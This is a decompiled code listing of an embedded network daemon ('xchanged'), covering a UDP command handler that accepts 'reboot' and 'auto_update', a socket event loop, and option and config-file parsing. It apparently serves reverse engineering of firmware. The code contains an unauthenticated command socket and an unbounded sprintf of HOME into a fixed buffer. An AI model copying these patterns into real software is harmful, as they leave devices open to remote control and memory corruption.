    pbVar2 = pbVar3;
    pbVar4 = (byte *)"reboot";
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      bVar6 = *pbVar2 < *pbVar4;
      bVar8 = *pbVar2 == *pbVar4;
      pbVar2 = pbVar2 + 1;
      pbVar4 = pbVar4 + 1;
    } while (bVar8);
    bVar7 = false;
    if ((!bVar6 && !bVar8) == bVar6) {
      sendto_php(xchanged,"try to reboot",0xd);
      dlog(0,"handle_phpco_msg","phpco.c",0x29,"try to reboot");
      close(xchanged->sock);
      close(xchanged->phpsock);
      sleep(1);
      system("/usr/local/smb_scheduler/run_scheduler");
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
    iVar1 = 0xb;
    bVar6 = false;
    pbVar2 = (byte *)"auto_update";
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      bVar7 = *pbVar3 < *pbVar2;
      bVar6 = *pbVar3 == *pbVar2;
      pbVar3 = pbVar3 + 1;
      pbVar2 = pbVar2 + 1;
    } while (bVar6);
    if ((!bVar7 && !bVar6) == bVar7) {
      human_check();
    }
    else if (xchanged->init_step == 0) {
      sendto_php(xchanged,"xchanged is not init",0x14);
    }
    else {
      pcVar5 = xchanged->sendbuf;
      for (iVar1 = len; iVar1 != 0; iVar1 = iVar1 + -1) {
        *pcVar5 = *buf;
        buf = buf + 1;
        pcVar5 = pcVar5 + 1;
      }
      xchanged->sendlen = len;
      xchanged->phpflag = 1;
      sendto_cli(xchanged);
    }
  }
  return;
}



/* FUNCTION phpco_callback @ 08052bde */

void phpco_callback(xchanged *xchanged,uint32_t events,int fd)

{
  bool bVar1;
  int *piVar2;
  uchar local_80c [2048];
  int local_c;
  ssize_t local_8;
  
  if ((events & 1) != 0) {
                    /* Unresolved local var: int count@[???]
                       Unresolved local var: int len@[???]
                       Unresolved local var: uchar[2048] buf@[???] */
    local_c = 0;
    memset(local_80c,0,0x800);
    xchanged->php_addr_len = 0x10;
    do {
      local_8 = recvfrom(fd,local_80c,0x800,0,(sockaddr *)&xchanged->php_addr,
                         &xchanged->php_addr_len);
      if (-1 < local_8) {
        handle_phpco_msg(xchanged,local_80c,local_8);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"phpco_callback","phpco.c",0x5e);
  }
  return;
}



/* FUNCTION phpco_svr_init @ 08052cc8 */

int phpco_svr_init(xchanged *xchanged,int phpport)

{
  uint16_t uVar1;
  int iVar2;
  sockaddr local_18;
  int local_8;
  
  local_18.sa_data[2] = '\0';
  local_18.sa_data[3] = '\0';
  local_18.sa_data[4] = '\0';
  local_18.sa_data[5] = '\0';
                    /* Unresolved local var: sockaddr_in server@[???]
                       Unresolved local var: int sock@[???] */
  local_18.sa_data[6] = '\0';
  local_18.sa_data[7] = '\0';
  local_18.sa_data[8] = '\0';
  local_18.sa_data[9] = '\0';
  local_18.sa_data[10] = '\0';
  local_18.sa_data[0xb] = '\0';
  local_18.sa_data[0xc] = '\0';
  local_18.sa_data[0xd] = '\0';
  local_18.sa_family = 2;
  local_18.sa_data[0] = '\0';
  local_18.sa_data[1] = '\0';
  local_8 = socket(2,2,0);
  if (local_8 < 0) {
    WriteToLog("phpco_svr_init","phpco.c",0x6c,"socket create error:%m");
                    /* WARNING: Subroutine does not return */
    exit(-1);
  }
  local_18.sa_data._2_4_ = htonl(0);
  uVar1 = htons((uint16_t)phpport);
  local_18.sa_data[0] = (char)uVar1;
  local_18.sa_data[1] = (char)(uVar1 >> 8);
  iVar2 = bind(local_8,&local_18,0x10);
  if (iVar2 < 0) {
    WriteToLog("phpco_svr_init","phpco.c",0x73,"bind error:%m");
                    /* WARNING: Subroutine does not return */
    exit(-1);
  }
  register_sock(local_8,1,xchanged,phpco_callback);
  xchanged->phpsock = local_8;
  return local_8;
}



/* FUNCTION find_registered_sock @ 08052de8 */

int find_registered_sock(int param_1,int param_2,int param_3)

{
  int local_8;
  
  local_8 = 0;
  while( true ) {
    if (pfd_count <= local_8) {
      return -1;
    }
    if (((*(int *)(local_8 * 8 + pfd_list) == param_1) &&
        (*(int *)(local_8 * 8 + pfd_call_backs) == param_2)) &&
       (*(int *)(local_8 * 8 + pfd_call_backs + 4) == param_3)) break;
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION unregister_object @ 08052e5f */

void unregister_object(int param_1)

{
  int local_8;
  
  for (local_8 = 0; local_8 < pfd_count; local_8 = local_8 + 1) {
    if (*(int *)(local_8 * 8 + pfd_call_backs) == param_1) {
      *(undefined4 *)(local_8 * 8 + pfd_list) = 0xffffffff;
      *(undefined2 *)(local_8 * 8 + pfd_list + 4) = 0;
      pfd_defrag = pfd_defrag + 1;
    }
  }
  scheduler_delete_all(&__app_thread_scheduler,param_1);
  return;
}



/* FUNCTION unregister_sock @ 08052ee1 */

void unregister_sock(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  
  iVar1 = find_registered_sock(param_1,param_2,param_3);
  if (-1 < iVar1) {
    *(undefined4 *)(iVar1 * 8 + pfd_list) = 0xffffffff;
    *(undefined2 *)(iVar1 * 8 + pfd_list + 4) = 0;
    pfd_defrag = pfd_defrag + 1;
  }
  return;
}



/* FUNCTION register_sock @ 08052f44 */

int register_sock(undefined4 param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  
  iVar1 = find_registered_sock(param_1,param_3,param_4);
  if (-1 < iVar1) {
    *(undefined2 *)((int)pfd_list + iVar1 * 8 + 4) = param_2;
    return iVar1;
  }
  if (pfd_size < pfd_count + 1) {
    iVar1 = pfd_size + 0x10;
    pvVar2 = realloc(pfd_list,iVar1 * 8);
    if (pvVar2 == (void *)0x0) {
      return -1;
    }
    pfd_list = pvVar2;
    pvVar2 = realloc(pfd_call_backs,iVar1 * 8);
    if (pvVar2 == (void *)0x0) {
      return -1;
    }
    pfd_size = iVar1;
    pfd_call_backs = pvVar2;
  }
  *(undefined4 *)(pfd_count * 8 + (int)pfd_list) = param_1;
  *(undefined2 *)((int)pfd_list + pfd_count * 8 + 4) = param_2;
  *(undefined4 *)(pfd_count * 8 + (int)pfd_call_backs) = param_3;
  *(undefined4 *)((int)pfd_call_backs + pfd_count * 8 + 4) = param_4;
  pfd_count = pfd_count + 1;
  return pfd_count;
}



/* FUNCTION pfd_defragment @ 08053090 */

void pfd_defragment(void)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  int local_c;
  int local_8;
  
  local_8 = 0;
  local_c = 0;
  do {
    if (pfd_count <= local_c) {
LAB_08053156:
      for (; local_c < pfd_count; local_c = local_c + 1) {
        if (*(int *)(local_c * 8 + pfd_list) != -1) {
          puVar1 = (undefined4 *)(local_8 * 8 + pfd_list);
          puVar2 = (undefined4 *)(local_c * 8 + pfd_list);
          uVar3 = puVar2[1];
          *puVar1 = *puVar2;
          puVar1[1] = uVar3;
          puVar1 = (undefined4 *)(local_8 * 8 + pfd_call_backs);
          puVar2 = (undefined4 *)(local_c * 8 + pfd_call_backs);
          uVar3 = puVar2[1];
          *puVar1 = *puVar2;
          puVar1[1] = uVar3;
          local_8 = local_8 + 1;
        }
      }
      pfd_defrag = 0;
      pfd_count = local_8;
      return;
    }
    if (*(int *)(local_c * 8 + pfd_list) == -1) {
      local_8 = local_c;
      local_c = local_c + 1;
      goto LAB_08053156;
    }
    local_c = local_c + 1;
  } while( true );
}



/* FUNCTION sigio_handler @ 08053174 */

void sigio_handler(void)

{
  signal(0xd,sigio_handler);
  dlog(0,"sigio_handler","app.c",0xc9,"SIGPIPE!");
  return;
}



/* FUNCTION send_debug_message @ 080531bc */

void send_debug_message(void *param_1,size_t param_2)

{
  if (debug_server_addr != (sockaddr *)0x0) {
    dlog(0,"send_debug_message","app.c",0xd7,"sending info to debug server...");
    sendto(debug_sock,param_1,param_2,0,debug_server_addr,debug_server_addrlen);
  }
  return;
}



/* FUNCTION dump_call_stack @ 08053235 */

void dump_call_stack(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  void *param4;
  int iVar1;
  char *param3;
  int iVar2;
  int local_20;
  size_t local_1c;
  
  ptr_4709._0_4_ = param_3;
  iVar1 = __btrace_from(param_1,param_2,0x8061324,0xff);
  if (-1 < iVar1) {
    local_1c = 0;
    for (local_20 = 0; local_20 < iVar1; local_20 = local_20 + 1) {
      param4 = *(void **)(ptr_4709 + local_20 * 4);
      param3 = (char *)addr_to_name(*(undefined4 *)(ptr_4709 + local_20 * 4));
      iVar2 = sprintf(buf_4710 + local_1c,"%d: %s:[%p]\n",local_20,param3,param4);
      local_1c = local_1c + iVar2;
    }
    send_debug_message(buf_4710,local_1c);
    write(0,buf_4710,local_1c);
    fsync(0);
    close(0);
  }
  return;
}



/* FUNCTION init_random_seed @ 08053328 */

void init_random_seed(void)

{
  ssize_t sVar1;
  uint uVar2;
  uint local_1c;
  timeval local_18;
  int local_10;
  uint local_c;
  char *local_8;
  
  local_c = 0;
  gettimeofday(&local_18,(__timezone_ptr_t)0x0);
  local_c = local_c ^ local_18.tv_sec ^ local_18.tv_usec;
  local_10 = open("/dev/audio",0x800);
  if (-1 < local_10) {
    sVar1 = read(local_10,&local_1c,4);
    if (0 < sVar1) {
      local_c = local_c ^ local_1c;
    }
    close(local_10);
  }
  local_8 = getenv("USERNAME");
  if (local_8 == (char *)0x0) {
    local_8 = getenv("USER");
    if (local_8 == (char *)0x0) goto LAB_080533e6;
  }
  uVar2 = r5_hash(local_8,0xffffffff);
  local_c = local_c ^ uVar2;
LAB_080533e6:
  srand(local_c);
  return;
}



/* FUNCTION app_atexit @ 080533f3 */

void app_atexit(void)

{
  int local_8;
  
  dlog(0,"app_atexit","app.c",0x17d,"exiting ...");
  flush_log_msg();
  for (local_8 = 0; local_8 < 0x100; local_8 = local_8 + 1) {
    fsync(local_8);
    close(local_8);
  }
  return;
}



/* FUNCTION app_init @ 08053458 */

undefined4 app_init(undefined4 param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_3 != 0) {
    iVar1 = parse_args(param_1,param_2,param_3);
    if (iVar1 < 0) {
                    /* WARNING: Subroutine does not return */
      exit(-1);
    }
    load_config_file(param_3,param_4);
    load_env(param_3);
  }
  scheduler_init(&__app_thread_scheduler);
  signal(0xd,sigio_handler);
  atexit(app_atexit);
  return 0;
}



/* FUNCTION dispatch_sock_events @ 080534dd */

void dispatch_sock_events(int param_1)

{
  int iVar1;
  int local_10;
  uint local_c;
  
  local_10 = 0;
  while ((local_10 < pfd_count && (param_1 != 0))) {
    if ((*(short *)(local_10 * 8 + pfd_list + 6) != 0) && (-1 < *(int *)(local_10 * 8 + pfd_list)))
    {
      local_c = 0;
      if (((*(ushort *)(local_10 * 8 + pfd_list + 6) & 1) != 0) ||
         ((*(ushort *)(local_10 * 8 + pfd_list + 6) & 2) != 0)) {
        local_c = 1;
      }
      if ((*(ushort *)(local_10 * 8 + pfd_list + 6) & 4) != 0) {
        local_c = local_c | 4;
      }
      if ((*(ushort *)(local_10 * 8 + pfd_list + 6) & 0xfff8) != 0) {
        local_c = local_c | 8;
        dlog(0,"dispatch_sock_events","app.c",0x1d4,"error: %d",
             *(undefined4 *)(local_10 * 8 + pfd_list));
      }
      iVar1 = log_function_enter(*(undefined4 *)(local_10 * 8 + pfd_call_backs + 4));
      if (iVar1 != 0) {
        (**(code **)(local_10 * 8 + pfd_call_backs + 4))
                  (*(undefined4 *)(local_10 * 8 + pfd_call_backs),local_c,
                   *(undefined4 *)(local_10 * 8 + pfd_list));
      }
      log_function_exit(*(undefined4 *)(local_10 * 8 + pfd_call_backs + 4));
      *(undefined2 *)(local_10 * 8 + pfd_list + 6) = 0;
      param_1 = param_1 + -1;
    }
    local_10 = local_10 + 1;
  }
  return;
}



/* FUNCTION app_run @ 080536a5 */

uint app_run(void)

{
  int iVar1;
  int local_8;
  
  while (quit_flag == 0) {
    if (pfd_defrag != 0) {
      pfd_defragment();
    }
    iVar1 = poll(pfd_list,pfd_count,0);
    if (0 < iVar1) {
      dispatch_sock_events(iVar1);
    }
    if (iVar1 < 0) {
      logsyserr(0,"app_run","app.c",0x1ea);
    }
    iVar1 = timer_check_timeout();
    if (pfd_defrag != 0) {
      pfd_defragment();
    }
    iVar1 = poll(pfd_list,pfd_count,iVar1);
    if (0 < iVar1) {
      dispatch_sock_events(iVar1);
    }
    if (iVar1 < 0) {
      logsyserr(0,"app_run","app.c",500);
    }
  }
  for (local_8 = 0; local_8 < 1000; local_8 = local_8 + 1) {
    timer_check_timeout();
  }
  return quit_flag & 0xffff;
}



/* FUNCTION _app_schedule @ 080537c3 */

void _app_schedule(void)

{
  int iVar1;
  
  if (pfd_defrag != 0) {
    pfd_defragment();
  }
  iVar1 = poll(pfd_list,pfd_count,0);
  if (0 < iVar1) {
    dispatch_sock_events(iVar1);
  }
  timer_check_timeout();
  return;
}



/* FUNCTION app_quit @ 08053811 */

void app_quit(ushort param_1)

{
  quit_flag = param_1 | 0xff0000;
  return;
}



/* FUNCTION find_option @ 08053824 */

int * find_option(int *param_1,char *param_2,size_t param_3)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  int *local_c;
  
  do {
    if (*param_1 == 0) {
      if (param_2 == (char *)0x0) {
        local_c = param_1;
      }
      else {
        local_c = (int *)0x0;
      }
      return local_c;
    }
    if ((int)param_3 < 1) {
      if ((param_2 != (char *)0x0) && (iVar2 = strcmp((char *)*param_1,param_2), iVar2 == 0)) {
        return param_1;
      }
    }
    else {
      uVar3 = 0xffffffff;
      pcVar4 = (char *)*param_1;
      do {
        if (uVar3 == 0) break;
        uVar3 = uVar3 - 1;
        cVar1 = *pcVar4;
        pcVar4 = pcVar4 + 1;
      } while (cVar1 != '\0');
      if ((~uVar3 - 1 == param_3) && (iVar2 = strncmp((char *)*param_1,param_2,param_3), iVar2 == 0)
         ) {
        return param_1;
      }
    }
    param_1 = param_1 + 5;
  } while( true );
}



/* FUNCTION find_option_short @ 080538d5 */

int * find_option_short(int *param_1,char param_2)

{
  while( true ) {
    if (*param_1 == 0) {
      return (int *)0x0;
    }
    if ((char)param_1[1] == param_2) break;
    param_1 = param_1 + 5;
  }
  return param_1;
}



/* FUNCTION find_optent @ 08053910 */

int * find_optent(char *param_1)

{
  int iVar1;
  int *local_8;
  
  local_8 = app_optlist;
  while( true ) {
    if (local_8 == (int *)0x0) {
      return (int *)0x0;
    }
    if (((char *)*local_8 == param_1) ||
       (((param_1 != (char *)0x0 && (*local_8 != 0)) &&
        (iVar1 = strcmp((char *)*local_8,param_1), iVar1 == 0)))) break;
    local_8 = (int *)local_8[5];
  }
  return local_8;
}



/* FUNCTION parse_list @ 08053974 */

int parse_list(int param_1,int *param_2,char param_3)

{
  int local_8;
  
  for (local_8 = 0;
      (*(char *)(local_8 + param_1) != '\0' && (*(char *)(local_8 + param_1) != param_3));
      local_8 = local_8 + 1) {
  }
  if (param_2 != (int *)0x0) {
    if (*(char *)(local_8 + param_1) == param_3) {
      *param_2 = param_1 + 1 + local_8;
    }
    else {
      *param_2 = local_8 + param_1;
    }
  }
  return local_8;
}



/* FUNCTION add_value @ 080539e0 */

undefined4 add_value(int param_1,char *param_2,int param_3)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  int iVar4;
  char *pcVar5;
  undefined4 local_20;
  void *local_18;
  uint local_10;
  
  local_18 = *(void **)(param_1 + 0xc);
  local_10 = 0;
  if (*(int *)(param_1 + 0xc) == 0) {
    local_18 = malloc(0x10);
    if (local_18 == (void *)0x0) {
      return 0xffffffff;
    }
    *(void **)(param_1 + 0xc) = local_18;
  }
  else {
    for (; *(int *)(local_10 * 4 + (int)local_18) != 0; local_10 = local_10 + 1) {
    }
    if ((local_10 & 3) == 0) {
      local_18 = realloc(local_18,local_10 * 4 + 0x10);
      if (local_18 == (void *)0x0) {
        return 0xffffffff;
      }
      *(void **)(param_1 + 0xc) = local_18;
    }
  }
  if (param_3 < 1) {
    uVar3 = 0xffffffff;
    pcVar2 = param_2;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar2;
      pcVar2 = pcVar2 + 1;
    } while (cVar1 != '\0');
    param_3 = ~uVar3 - 1;
  }
  pcVar2 = malloc(param_3 + 1);
  if (pcVar2 == (char *)0x0) {
    local_20 = 0xffffffff;
  }
  else {
    pcVar5 = pcVar2;
    for (iVar4 = param_3; iVar4 != 0; iVar4 = iVar4 + -1) {
      *pcVar5 = *param_2;
      param_2 = param_2 + 1;
      pcVar5 = pcVar5 + 1;
    }
    pcVar2[param_3] = '\0';
    *(char **)(local_10 * 4 + (int)local_18) = pcVar2;
    *(undefined4 *)((local_10 + 1) * 4 + (int)local_18) = 0;
    local_20 = 0;
  }
  return local_20;
}



/* FUNCTION add_long_vector @ 08053b14 */

undefined4 add_long_vector(int param_1,char *param_2,int param_3)

{
  uint *puVar1;
  char cVar2;
  ushort **ppuVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  undefined4 local_34;
  char *local_30;
  char local_2c [20];
  uint *local_18;
  uint local_14;
  
  local_18 = *(uint **)(param_1 + 0x10);
  if (*(int *)(param_1 + 0x10) == 0) {
    local_18 = malloc(0x10);
    if (local_18 == (uint *)0x0) {
      return 0xffffffff;
    }
    local_14 = 0;
    *(uint **)(param_1 + 0x10) = local_18;
  }
  else {
    local_14 = *local_18;
    if ((local_14 & 3) == 0) {
      local_18 = realloc(local_18,local_14 * 4 + 0x10);
      if (local_18 == (uint *)0x0) {
        return 0xffffffff;
      }
      *(uint **)(param_1 + 0x10) = local_18;
    }
  }
  while (ppuVar3 = __ctype_b_loc(), ((*ppuVar3)[*param_2] & 0x2000) != 0) {
    param_2 = param_2 + 1;
  }
  if (param_3 < 1) {
    uVar4 = 0xffffffff;
    pcVar6 = param_2;
    do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar2 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar2 != '\0');
    param_3 = ~uVar4 - 1;
  }
  while (ppuVar3 = __ctype_b_loc(), ((*ppuVar3)[param_2[param_3 + -1]] & 0x2000) != 0) {
    param_3 = param_3 + -1;
  }
  if ((param_3 == 0) || (0x13 < param_3)) {
    local_34 = 0xffffffff;
  }
  else {
    pcVar6 = local_2c;
    for (iVar5 = param_3; iVar5 != 0; iVar5 = iVar5 + -1) {
      *pcVar6 = *param_2;
      param_2 = param_2 + 1;
      pcVar6 = pcVar6 + 1;
    }
    local_2c[param_3] = '\0';
    puVar1 = local_18 + local_14 + 1;
    uVar4 = strtol(local_2c,&local_30,0);
    *puVar1 = uVar4;
    if ((local_2c == local_30) || (*local_30 != '\0')) {
      local_34 = 0xffffffff;
    }
    else {
      *local_18 = local_14 + 1;
      local_34 = 0;
    }
  }
  return local_34;
}



/* FUNCTION set_value @ 08053cc1 */

undefined4 set_value(int param_1,char *param_2)

{
  char *pcVar1;
  
  if (*(int *)(param_1 + 0xc) != 0) {
    free(*(void **)(param_1 + 0xc));
  }
  pcVar1 = strdup(param_2);
  *(char **)(param_1 + 0xc) = pcVar1;
  return 0;
}



/* FUNCTION set_long_vector @ 08053cf9 */

undefined4 set_long_vector(int param_1,undefined4 param_2)

{
  void *pvVar1;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    pvVar1 = malloc(4);
    *(void **)(param_1 + 0x10) = pvVar1;
  }
  **(undefined4 **)(param_1 + 0x10) = param_2;
  return 0;
}



/* FUNCTION inc_vector @ 08053d35 */

undefined4 inc_vector(int param_1)

{
  void *pvVar1;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    pvVar1 = malloc(4);
    *(void **)(param_1 + 0x10) = pvVar1;
  }
  **(int **)(param_1 + 0x10) = **(int **)(param_1 + 0x10) + 1;
  return 0;
}



/* FUNCTION setopt_arg @ 08053d76 */

undefined4 setopt_arg(int *param_1,char *param_2)

{
  char *pcVar1;
  int iVar2;
  char *local_20;
  char *local_1c;
  char *local_18;
  undefined4 *local_14;
  undefined4 local_10;
  undefined4 local_c;
  long local_8;
  
  local_14 = (undefined4 *)find_optent(*param_1);
  if (local_14 == (undefined4 *)0x0) {
    local_14 = malloc(0x18);
    *local_14 = 0;
    local_14[1] = 0;
    local_14[2] = 0;
    local_14[3] = 0;
    local_14[4] = 0;
    local_14[5] = 0;
    if (*param_1 != 0) {
      pcVar1 = strdup((char *)*param_1);
      *local_14 = pcVar1;
    }
    local_14[1] = param_1[3];
    local_14[5] = app_optlist;
    app_optlist = local_14;
  }
  if ((param_1[3] & 0x80U) == 0) {
    if (param_1[3] == 0) {
      set_value(local_14,&DAT_0805f0a0);
    }
    else if (param_1[3] == 2) {
      local_8 = strtol(param_2,&local_20,0);
      if ((local_20 == param_2) || (*local_20 != '\0')) {
        return 0xffffffff;
      }
      iVar2 = set_value(local_14,param_2);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
      iVar2 = set_long_vector(local_14,local_8);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
    }
    else {
      iVar2 = set_value(local_14,param_2);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
    }
  }
  else if ((param_1[3] & 0xffffff7fU) == 0) {
    iVar2 = inc_vector(local_14);
    if (iVar2 < 0) {
      return 0xffffffff;
    }
  }
  else if ((param_1[3] & 0xffffff7fU) == 2) {
    while (*param_2 != '\0') {
      local_10 = parse_list(param_2,&local_18,0x2c);
      iVar2 = add_value(local_14,param_2,local_10);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
      iVar2 = add_long_vector(local_14,param_2,local_10);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
      param_2 = local_18;
    }
  }
  else {
    while (*param_2 != '\0') {
      local_c = parse_list(param_2,&local_1c,0x2c);
      add_value(local_14,param_2,local_c);
      param_2 = local_1c;
    }
    local_14[4] = local_14[3];
  }
  return 0;
}



/* FUNCTION parse_args @ 08054004 */

int parse_args(int param_1,int param_2,undefined4 param_3)

{
  uchar *puVar1;
  char cVar2;
  char *pcVar3;
  int iVar4;
  char *pcVar5;
  undefined4 *puVar6;
  int iVar7;
  uint uVar8;
  char *pcVar9;
  int local_1c;
  uchar *local_18;
  int local_10;
  
  local_1c = 0;
  do {
    while( true ) {
      while( true ) {
        while( true ) {
          iVar4 = local_1c + 1;
          if (param_1 <= iVar4) {
            return 0;
          }
          pcVar3 = *(char **)(iVar4 * 4 + param_2);
          if (*pcVar3 == '-') break;
          iVar7 = find_option(param_3,0,0);
          if (*(int *)(iVar7 + 0xc) == 0) {
            fwrite("Warning: no argument needed!\n",1,0x1d,stderr);
          }
          setopt_arg(iVar7,*(undefined4 *)(iVar4 * 4 + param_2));
          local_1c = iVar4;
        }
        local_18 = (uchar *)(pcVar3 + 1);
        if (*local_18 == '-') break;
        local_1c = iVar4;
        if (*local_18 == '\0') {
          iVar7 = find_option(param_3,0,0);
          if (*(int *)(iVar7 + 0xc) == 0) {
            fwrite("Warning: no argument needed!\n",1,0x1d,stderr);
          }
          setopt_arg(iVar7,*(undefined4 *)(iVar4 * 4 + param_2));
        }
        else {
          while (*local_18 != '\0') {
            puVar1 = local_18 + 1;
            iVar4 = find_option_short(param_3,(int)(char)*local_18);
            if (iVar4 == 0) {
              return local_1c;
            }
            if ((*(uint *)(iVar4 + 0xc) & 0xffffff7f) == 0) {
              iVar4 = setopt_arg(iVar4,&DAT_0805f0a0);
              local_18 = puVar1;
              if (iVar4 < 0) {
                return -1;
              }
            }
            else {
              if ((*puVar1 != '\0') || (param_1 <= local_1c + 1)) {
                fprintf(stderr,"option \"-%c\" require an argument\n",*local_18);
                return -1;
              }
              local_1c = local_1c + 1;
              setopt_arg(iVar4,*(undefined4 *)(local_1c * 4 + param_2));
              local_18 = puVar1;
            }
          }
        }
      }
      pcVar3 = pcVar3 + 2;
      if (*pcVar3 != '\0') break;
      local_1c = local_1c + 2;
      if (local_1c < param_1) {
        iVar4 = find_option(param_3,0,0);
        if (*(int *)(iVar4 + 0xc) == 0) {
          fwrite("Warning: no argument needed!\n",1,0x1d,stderr);
        }
        setopt_arg(iVar4,*(undefined4 *)(local_1c * 4 + param_2));
      }
    }
    pcVar5 = strchr(pcVar3,0x3d);
    if (pcVar5 == (char *)0x0) {
      uVar8 = 0xffffffff;
      pcVar9 = pcVar3;
      do {
        if (uVar8 == 0) break;
        uVar8 = uVar8 - 1;
        cVar2 = *pcVar9;
        pcVar9 = pcVar9 + 1;
      } while (cVar2 != '\0');
      local_10 = ~uVar8 - 1;
    }
    else {
      local_10 = (int)pcVar5 - (int)pcVar3;
    }
    puVar6 = (undefined4 *)find_option(param_3,pcVar3,local_10);
    if (puVar6 == (undefined4 *)0x0) {
      return iVar4;
    }
    if ((puVar6[3] & 0xffffff7f) == 0) {
      if (pcVar5 != (char *)0x0) {
        fprintf(stderr,"Warning: option \"--%s\" should not have an argument\n",(char *)*puVar6);
      }
      iVar7 = setopt_arg(puVar6,0);
      local_1c = iVar4;
      if (iVar7 < 0) {
        return -1;
      }
    }
    else if (pcVar5 == (char *)0x0) {
      local_1c = local_1c + 2;
      if ((local_1c == param_1) ||
         ((**(char **)(local_1c * 4 + param_2) == '-' &&
          (*(char *)(*(int *)(local_1c * 4 + param_2) + 1) != '\0')))) {
        fprintf(stderr,"option \"%s\" require an argument\n",*(char **)(local_1c * 4 + param_2));
        return -1;
      }
      iVar4 = setopt_arg(puVar6,*(undefined4 *)(local_1c * 4 + param_2));
      if (iVar4 < 0) {
        return -1;
      }
    }
    else {
      iVar7 = setopt_arg(puVar6,pcVar5 + 1);
      local_1c = iVar4;
      if (iVar7 < 0) {
        return -1;
      }
    }
  } while( true );
}



/* FUNCTION parse_config_file @ 0805443d */

void parse_config_file(undefined4 param_1,FILE *param_2)

{
  char cVar1;
  ushort **ppuVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  char local_41c [1024];
  int local_1c;
  undefined4 *local_18;
  char *local_14;
  char *local_10;
  char *local_c;
  
  local_1c = 0;
  memset(local_41c,0,0x400);
  do {
    do {
      pcVar4 = fgets(local_41c,0x3ff,param_2);
      if (pcVar4 == (char *)0x0) {
        return;
      }
      local_14 = local_41c;
      while( true ) {
        ppuVar2 = __ctype_b_loc();
        if (((*ppuVar2)[*local_14] & 0x2000) == 0) break;
        local_14 = local_14 + 1;
      }
    } while ((*local_14 == '#') || (*local_14 == '\0'));
    uVar5 = 0xffffffff;
    pcVar4 = local_14;
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar4;
      pcVar4 = pcVar4 + 1;
    } while (cVar1 != '\0');
    local_10 = local_14 + (~uVar5 - 2);
    while( true ) {
      ppuVar2 = __ctype_b_loc();
      if (((*ppuVar2)[*local_10] & 0x2000) == 0) break;
      local_10 = local_10 + -1;
    }
    *local_10 = '\0';
    pcVar4 = strchr(local_14,0x3d);
    local_10 = pcVar4;
    if (pcVar4 != (char *)0x0) {
      *pcVar4 = '\0';
      local_10 = pcVar4 + 1;
      local_c = pcVar4;
      while( true ) {
        local_c = local_c + -1;
        ppuVar2 = __ctype_b_loc();
        if (((*ppuVar2)[*local_c] & 0x2000) == 0) break;
        *local_c = '\0';
      }
    }
    local_18 = (undefined4 *)find_option(param_1,local_14,0);
    if (local_18 == (undefined4 *)0x0) {
      fprintf(stderr,"invalid line %d\n",local_1c);
    }
    else {
      iVar3 = find_optent(*local_18);
      if (iVar3 == 0) {
        setopt_arg(local_18,local_10);
      }
    }
  } while( true );
}



/* FUNCTION load_config_file @ 08054614 */

void load_config_file(int *param_1,char *param_2)

{
  int iVar1;
  char *param2;
  char local_98 [128];
  int *local_18;
  int *local_14;
  FILE *local_10;
  char *local_c;
  int local_8;
  
  local_18 = (int *)0x0;
  local_14 = param_1;
  do {
    if (*local_14 == 0) {
LAB_0805464c:
      if ((local_18 == (int *)0x0) || (iVar1 = app_getopt(*local_18,1,0), iVar1 == 0)) {
        param2 = getenv("HOME");
        sprintf(local_98,"%s/.%src",param2,param_2);
        local_10 = fopen(local_98,"r");
        if (local_10 != (FILE *)0x0) {
          parse_config_file(param_1,local_10);
          fclose(local_10);
        }
        sprintf(local_98,"/etc/%s.conf",param_2);
        local_10 = fopen(local_98,"r");
        if (local_10 != (FILE *)0x0) {
          parse_config_file(param_1,local_10);
          fclose(local_10);
        }
      }
      else {
        local_8 = 0;
        while( true ) {
          iVar1 = local_8;
          local_8 = local_8 + 1;
          local_c = (char *)app_getopt(*local_18,1,iVar1);
          if (local_c == (char *)0x0) break;
          local_10 = fopen(local_c,"r");
          if (local_10 != (FILE *)0x0) {
            parse_config_file(param_1,local_10);
            fclose(local_10);
          }
        }
      }
      return;
    }
    if (local_14[3] == 0x7f) {
      local_18 = local_14;
      goto LAB_0805464c;
    }
    local_14 = local_14 + 5;
  } while( true );
}



/* FUNCTION load_env @ 080547ad */

void load_env(int *param_1)

{
  char *pcVar1;
  int iVar2;
  int *local_10;
  
  for (local_10 = param_1; *local_10 != 0; local_10 = local_10 + 5) {
    if (local_10[2] != 0) {
      pcVar1 = getenv((char *)local_10[2]);
      if (pcVar1 != (char *)0x0) {
        iVar2 = find_optent(*local_10);
        if ((iVar2 == 0) || (*(int *)(iVar2 + 0xc) == 0)) {
          setopt_arg(local_10,pcVar1);
        }
      }
    }
  }
  return;
}



/* FUNCTION app_getoptv @ 0805481d */

undefined4 app_getoptv(undefined4 param_1)

{
  int iVar1;
  undefined4 local_18;
  
  iVar1 = find_optent(param_1);
  if (iVar1 == 0) {
    local_18 = 0;
  }
  else {
    local_18 = *(undefined4 *)(iVar1 + 0x10);
  }
  return local_18;
}



